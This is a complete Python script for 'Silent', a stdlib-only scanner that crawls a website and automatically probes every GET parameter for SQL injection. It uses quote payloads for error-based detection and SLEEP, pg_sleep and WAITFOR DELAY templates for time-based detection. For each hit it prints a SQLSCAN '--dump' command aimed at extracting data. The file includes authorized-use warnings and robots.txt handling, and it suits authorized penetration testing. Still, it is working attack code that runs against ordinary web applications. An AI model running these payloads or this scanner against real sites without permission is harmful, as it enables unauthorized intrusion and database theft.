#!/usr/bin/env python3
"""
SILENT — automatic crawl + error/time-based SQLi hunting across every GET
parameter a site exposes, with no URL to target by hand.

This is deliberately narrow: for a single URL you already have, with
boolean/union/stacked techniques, WAF-bypass tricks or data extraction, use
SQLSCAN instead (https://forgejo.london.li/London088/SQLSCAN). Silent's only
job is the part SQLSCAN does not do: find every candidate parameter on a
site by itself, then flag which ones show a real, confirmed signal.

Two signals, both compared against a same-URL baseline to avoid false
positives on a site that is simply slow or always returns an error page:
  error — a quoting payload makes a known, DBMS-specific error message
          appear that was NOT already present in the baseline response.
  time  — a payload meant to sleep N seconds adds roughly N seconds versus
          the baseline, AND a second payload with a different sleep length
          scales accordingly. A single slow response is never enough.

Never dumps data, never attempts extraction, never tests POST forms.
Findings are heuristics: confirm each one by hand (e.g. with SQLSCAN)
before reporting it.

Authorized use only. Only target hosts/sites you own or have written
permission to test. Unauthorized scanning is illegal in many
jurisdictions. Respects robots.txt by default (--ignore-robots to skip).
Stdlib only, no external dependencies.
"""
from __future__ import annotations

import argparse
import http.client
import re
import shlex
import shutil
import ssl
import sys
import time
import urllib.robotparser as robotparser
from concurrent.futures import ThreadPoolExecutor
from html.parser import HTMLParser
from pathlib import Path
from urllib.parse import urlsplit, urljoin, urlencode, parse_qsl, urlunsplit


def clean(s):
    return "".join(ch if ch.isprintable() else "?" for ch in str(s))


class C:
    RESET  = "\033[0m"
    BOLD   = "\033[1m"
    GREEN1 = "\033[38;5;40m"
    GREEN2 = "\033[38;5;46m"
    GREEN3 = "\033[38;5;22m"
    WHITE1 = "\033[38;5;255m"
    RED    = "\033[38;5;196m"
    YELLOW = "\033[38;5;220m"
    CYAN   = "\033[38;5;51m"
    GREY   = "\033[38;5;245m"

    @classmethod
    def strip(cls):
        for name in ("RESET", "BOLD", "GREEN1", "GREEN2", "GREEN3", "WHITE1",
                     "RED", "YELLOW", "CYAN", "GREY"):
            setattr(cls, name, "")


BANNER = r"""
 ____  ___ _     _____ _   _ _____
/ ___||_ _| |   | ____| \ | |_   _|
\___ \ | || |   |  _| |  \| | | |
 ___) || || |___| |___| |\  | | |
|____/|___|_____|_____|_| \_| |_|
"""


def print_banner():
    palette = [C.GREEN1, C.GREEN2, C.GREEN3, C.GREEN2, C.GREEN1, C.WHITE1]
    for i, line in enumerate(BANNER.strip("\n").splitlines()):
        print(f"{palette[i % len(palette)]}{C.BOLD}{line}{C.RESET}")
    print(f"{C.GREY}      automatic-crawl error/time-based SQLi hunter  ·  "
          f"authorized use only{C.RESET}\n")


USER_AGENT = "Silent/1.0 (+authorized security testing)"
COMMON_PARAMS = ["id", "q", "search", "page", "cat", "item", "user", "sort"]
SKIP_EXT = (".png", ".jpg", ".jpeg", ".gif", ".svg", ".ico", ".css", ".js",
            ".pdf", ".zip", ".gz", ".woff", ".woff2", ".ttf", ".mp4", ".mp3",
            ".webp", ".xml", ".json", ".txt", ".map")

# Specific enough to avoid matching ordinary page text (e.g. a cookie
# banner saying "warning") — each one names a real DBMS error format.
ERROR_SIGS = [
    "you have an error in your sql syntax", "warning: mysqli", "warning: mysql_",
    "unknown column", "mysqlsyntaxerrorexception",
    "unterminated quoted string", "pg_query():", "pg_exec():",
    "postgresql query failed", "org.postgresql.util.psqlexception",
    "unclosed quotation mark after the character string",
    "microsoft ole db provider for odbc drivers",
    "incorrect syntax near", "sqlstate[42000]", "sqlstate[42s02]",
    "sqlite3.operationalerror", "sqlite3.programmingerror",
    "near \"\\\"\": syntax error", "ora-00933", "ora-00936", "ora-01756",
    "sql command not properly ended",
]

# (quote payload, sleep payload with a {n} placeholder for seconds)
ERROR_PAYLOADS = ["'", "\"", "')", "\")"]
TIME_TEMPLATES = [
    "' AND SLEEP({n})-- -", "\" AND SLEEP({n})-- -",
    "'||pg_sleep({n})||'", "' OR pg_sleep({n})-- -",
    "';WAITFOR DELAY '0:0:{n}'--",
]


def http_get(url, timeout, insecure, max_bytes=500_000):
    parts = urlsplit(url)
    port = parts.port or (443 if parts.scheme == "https" else 80)
    path = (parts.path or "/") + (f"?{parts.query}" if parts.query else "")
    conn = None
    t0 = time.monotonic()
    try:
        if parts.scheme == "https":
            ctx = ssl._create_unverified_context() if insecure else ssl.create_default_context()
            conn = http.client.HTTPSConnection(parts.hostname, port, timeout=timeout, context=ctx)
        else:
            conn = http.client.HTTPConnection(parts.hostname, port, timeout=timeout)
        conn.request("GET", path, headers={"User-Agent": USER_AGENT, "Accept": "*/*",
                                           "Connection": "close"})
        resp = conn.getresponse()
        body = resp.read(max_bytes)
        return {"status": resp.status, "body": body.decode("utf-8", "replace"),
                "ctype": (resp.getheader("Content-Type") or "").lower(),
                "elapsed": time.monotonic() - t0, "error": None}
    except Exception as exc:
        return {"status": None, "body": "", "ctype": "",
                "elapsed": time.monotonic() - t0, "error": clean(exc)}
    finally:
        if conn:
            try:
                conn.close()
            except Exception:
                pass


def fetch_robots(base, timeout):
    rp = robotparser.RobotFileParser()
    r = http_get(base + "/robots.txt", timeout, False)
    if r["status"] == 200:
        rp.parse(r["body"].splitlines())
    else:
        rp.allow_all = True
    return rp


class PageParser(HTMLParser):
    def __init__(self):
        super().__init__(convert_charrefs=True)
        self.links, self.forms = [], []
        self._form = None

    def handle_starttag(self, tag, attrs):
        a = {k: (v or "") for k, v in attrs}
        if tag == "a" and a.get("href"):
            self.links.append(a["href"])
        elif tag == "form":
            self._form = {"action": a.get("action", ""),
                          "method": a.get("method", "get").lower(), "fields": []}
        elif tag in ("input", "select") and self._form is not None and a.get("name"):
            if a.get("type", "text").lower() not in ("submit", "button", "image",
                                                       "file", "checkbox", "radio", "password"):
                self._form["fields"].append((a["name"], a.get("value", "") or "1"))

    def handle_endtag(self, tag):
        if tag == "form" and self._form is not None:
            self.forms.append(self._form)
            self._form = None


def with_param(url, name, value):
    p = urlsplit(url)
    q = [(k, v) for k, v in parse_qsl(p.query, keep_blank_values=True) if k != name]
    q.append((name, value))
    return urlunsplit((p.scheme, p.netloc, p.path, urlencode(q), ""))


def find_sqlscan():
    """Locate SQLSCAN (https://forgejo.london.li/London088/SQLSCAN), the
    extraction tool silent intentionally defers to. Checked, in order: next
    to this script's parent folder (the usual sibling-repo layout) and the
    user's PATH. Returns None if neither is found."""
    sibling = Path(__file__).resolve().parent.parent / "SQLSCAN" / "sqlscan.py"
    if sibling.is_file():
        return str(sibling)
    on_path = shutil.which("sqlscan.py") or shutil.which("sqlscan")
    return on_path


def find_error(body, baseline_body):
    low, blow = body.lower(), baseline_body.lower()
    for sig in ERROR_SIGS:
        if sig in low and sig not in blow:
            return sig
    return None


def test_error_based(args, url, name, baseline):
    for payload in ERROR_PAYLOADS:
        r = http_get(with_param(url, name, payload), args.timeout, args.insecure)
        if r["error"] or r["status"] is None:
            continue
        sig = find_error(r["body"], baseline["body"])
        if sig:
            return {"url": url, "param": name, "kind": "error",
                    "detail": f"DBMS error appeared ({clean(sig)}) with payload {clean(payload)!r}"}
    return None


def test_time_based(args, url, name, baseline):
    n1, n2 = args.sleep, max(1, args.sleep - 2)
    for tpl in TIME_TEMPLATES:
        r1 = http_get(with_param(url, name, tpl.format(n=n1)), args.timeout + n1 + 2, args.insecure)
        if r1["error"] or r1["status"] is None:
            continue
        delta1 = r1["elapsed"] - baseline["elapsed"]
        if delta1 < n1 - 1:
            continue
        # Confirm with a shorter sleep: the delay must scale down, otherwise
        # this is just a generically slow endpoint, not a real injection.
        r2 = http_get(with_param(url, name, tpl.format(n=n2)), args.timeout + n2 + 2, args.insecure)
        if r2["error"] or r2["status"] is None:
            continue
        delta2 = r2["elapsed"] - baseline["elapsed"]
        if n2 - 1 <= delta2 < delta1 - (n1 - n2) / 2:
            return {"url": url, "param": name, "kind": "time",
                    "detail": f"response time scaled with SLEEP({n1})"
                              f"/SLEEP({n2}) (+{delta1:.1f}s / +{delta2:.1f}s "
                              f"over a {baseline['elapsed']:.1f}s baseline)"}
    return None


def test_param(args, url, name, results):
    baseline = http_get(url, args.timeout, args.insecure)
    if baseline["error"] or baseline["status"] is None:
        if args.verbose:
            print(f"  {C.GREY}{clean(url)} [{clean(name)}] -> {baseline['error']}{C.RESET}")
        return
    found = test_error_based(args, url, name, baseline)
    if not found and not args.no_time:
        found = test_time_based(args, url, name, baseline)
    if found:
        results.append(found)
    elif args.verbose:
        print(f"  {C.GREY}{clean(url)} [{clean(name)}] -> no signal{C.RESET}")


def run(args):
    scheme, netloc = args.scheme, args.netloc
    base = f"{scheme}://{netloc}"
    robots = None if args.ignore_robots else fetch_robots(base, args.timeout)

    def allowed(u):
        try:
            return robots is None or robots.can_fetch(USER_AGENT, u)
        except Exception:
            return True

    print(f"{C.GREY}Crawling {args.start} — depth {args.depth}, max {args.max_pages} pages, "
          f"{args.delay}s delay between page fetches{C.RESET}\n")

    seen, queue, targets, forms_post, ok_pages = set(), [(args.start, 0)], {}, 0, 0
    sp = urlsplit(args.start)
    if sp.query:
        key = (sp.path, tuple(sorted(k for k, _ in parse_qsl(sp.query, keep_blank_values=True))))
        targets.setdefault(key, args.start)
    while queue and ok_pages < args.max_pages:
        url, depth = queue.pop(0)
        if url in seen:
            continue
        seen.add(url)
        if not allowed(url):
            if args.verbose:
                print(f"  {C.GREY}skip (robots.txt): {clean(url)}{C.RESET}")
            continue
        r = http_get(url, args.timeout, args.insecure)
        if args.delay:
            time.sleep(args.delay)
        if r["error"] or r["status"] != 200 or "html" not in r["ctype"]:
            if args.verbose:
                print(f"  {C.GREY}{clean(url)} -> {r['status'] or r['error']}{C.RESET}")
            continue
        ok_pages += 1
        print(f"  {C.GREEN2}page{C.RESET}  {clean(url)}")
        pp = PageParser()
        try:
            pp.feed(r["body"])
        except Exception:
            pass
        cands = [urljoin(url, h) for h in pp.links]
        for f in pp.forms:
            if f["method"] != "get":
                forms_post += 1
                continue
            fu = urljoin(url, f["action"] or url)
            cands.append(fu.split("?")[0] + "?" + urlencode(f["fields"]))
        for c in cands:
            p = urlsplit(c)
            if p.scheme not in ("http", "https") or p.netloc != netloc:
                continue
            c = urlunsplit((p.scheme, p.netloc, p.path, p.query, ""))
            if p.query:
                key = (p.path, tuple(sorted(k for k, _ in parse_qsl(p.query, keep_blank_values=True))))
                targets.setdefault(key, c)
            if depth < args.depth and c not in seen and not p.path.lower().endswith(SKIP_EXT):
                queue.append((c, depth + 1))

    work = []
    for (_, names), u in targets.items():
        for n in names:
            work.append((u, n))
    if not args.no_guess:
        for n in COMMON_PARAMS:
            work.append((args.start, n))
    print(f"\n{C.GREY}Testing {len(work)} parameter(s) ({args.workers} workers)…{C.RESET}\n")
    results = []
    with ThreadPoolExecutor(max_workers=args.workers) as ex:
        for u, n in work:
            ex.submit(test_param, args, u, n, results)
    return results, forms_post, ok_pages


def report(results, forms_post):
    seen = set()
    sqlscan = find_sqlscan()
    for r in results:
        key = (r["url"].split("?")[0], r["param"], r["kind"])
        if key in seen:
            continue
        seen.add(key)
        col = C.RED if r["kind"] == "error" else C.YELLOW
        print(f"  {col}{C.BOLD}{r['kind'].upper():<6}{C.RESET} param {C.BOLD}{clean(r['param'])}{C.RESET} "
              f"on {clean(r['url'].split('?')[0])}\n"
              f"         {r['detail']}")
        target = clean(with_param(r["url"], r["param"], "1"))
        cmd = f"python3 {shlex.quote(sqlscan or 'sqlscan.py')} {shlex.quote(target)} --dump"
        print(f"         {C.CYAN}-> confirm + extract:{C.RESET} {cmd}")
    if forms_post:
        print(f"\n  {C.GREY}{forms_post} POST form(s) found and NOT tested (Silent is GET-only).{C.RESET}")
    if seen and not sqlscan:
        print(f"\n  {C.GREY}SQLSCAN not found next to this script or on PATH — "
              f"install it from https://forgejo.london.li/London088/SQLSCAN "
              f"to run the commands above.{C.RESET}")
    print(f"\n{C.BOLD}{len(seen)} finding(s){C.RESET}. Heuristic: confirm each one by hand "
          f"(SQLSCAN can go further: union/boolean/stacked, extraction).")
    return 2 if seen else 0


def parse_target(t):
    if "://" not in t:
        t = "http://" + t
    p = urlsplit(t)
    if p.scheme not in ("http", "https") or not p.hostname:
        return None
    return p


def main():
    ap = argparse.ArgumentParser(
        description="Silent — automatic crawl + error/time-based SQLi hunting "
                    "across every GET parameter a site exposes (authorized use only).")
    ap.add_argument("target", help="start URL, e.g. https://example.com/")
    ap.add_argument("-d", "--depth", type=int, default=1, help="link depth (default 1)")
    ap.add_argument("--max-pages", type=int, default=25, help="max pages to fetch (default 25)")
    ap.add_argument("--delay", type=float, default=0.3, help="seconds between page fetches (default 0.3)")
    ap.add_argument("-t", "--timeout", type=float, default=6.0, help="per-request timeout (default 6)")
    ap.add_argument("-w", "--workers", type=int, default=4,
                    help="concurrent parameter tests (default 4; time-based probes are slow "
                         "and noisy on a target, keep this low)")
    ap.add_argument("--sleep", type=int, default=4,
                    help="seconds for the time-based probe (default 4; a shorter, scaled-down "
                         "probe is sent too, to confirm)")
    ap.add_argument("--no-time", action="store_true", help="skip time-based probes entirely")
    ap.add_argument("--no-guess", action="store_true",
                    help="don't try common parameter names (id, q, search...) on the start page")
    ap.add_argument("--ignore-robots", action="store_true", help="don't honor robots.txt")
    ap.add_argument("-k", "--insecure", action="store_true", help="don't verify TLS certificates")
    ap.add_argument("-v", "--verbose", action="store_true", help="also print misses and skips")
    ap.add_argument("--no-color", action="store_true", help="disable colors")
    args = ap.parse_args()

    if args.workers < 1:
        ap.error("-w/--workers must be at least 1")
    if args.timeout <= 0:
        ap.error("-t/--timeout must be greater than 0")
    if args.sleep < 2:
        ap.error("--sleep must be at least 2")
    if args.depth < 0 or args.max_pages < 1:
        ap.error("-d must be >= 0 and --max-pages >= 1")
    if args.no_color or not sys.stdout.isatty():
        C.strip()
    try:
        sys.stdout.reconfigure(line_buffering=True)
    except Exception:
        pass

    print_banner()
    print(f"{C.GREY}Authorized use only — scan only sites you own or have permission "
          f"to test.{C.RESET}\n")
    p = parse_target(args.target)
    if not p:
        print(f"{C.RED}✗ could not parse target as an http(s) URL: {clean(args.target)}{C.RESET}")
        return 1
    args.scheme, args.netloc = p.scheme, p.netloc
    args.start = urlunsplit((p.scheme, p.netloc, p.path or "/", p.query, ""))
    results, forms_post, pages = run(args)
    if pages == 0:
        print(f"{C.RED}✗ no page could be fetched from the start URL.{C.RESET}")
        return 1
    return report(results, forms_post)


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        print(f"\n{C.RED}Interrupted.{C.RESET}")
        sys.exit(130)
